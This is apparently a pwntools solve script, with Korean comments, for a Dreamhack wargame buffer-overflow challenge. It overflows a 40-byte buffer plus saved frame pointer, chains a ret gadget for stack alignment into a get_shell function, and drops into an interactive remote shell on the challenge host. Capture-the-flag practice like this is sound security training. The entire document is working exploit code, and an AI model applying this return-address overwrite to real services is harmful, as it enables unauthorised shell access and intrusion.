from pwn import *

HOST = 'host8.dreamhack.games'
PORT = 22764

# 1. 주소 정보 설정
# ROPgadget으로 찾은 ret 가젯 주소
RET_GADGET_ADDR = 0x0040052e # 👈 예시 주소, 직접 찾은 값으로 수정!
GET_SHELL_ADDR = 0x004006aa 

# 2. 새로운 페이로드 구성
payload = b""
payload += b"A" * 40
payload += b"B" * 8
payload += p64(RET_GADGET_ADDR) # ret 가젯으로 먼저 점프
payload += p64(GET_SHELL_ADDR) # 그 다음 get_shell로 점프

# 3. 원격 접속 및 실행 (이하 동일)
p = remote(HOST, PORT)

p.sendlineafter(b'Input: ', payload)

p.interactive()
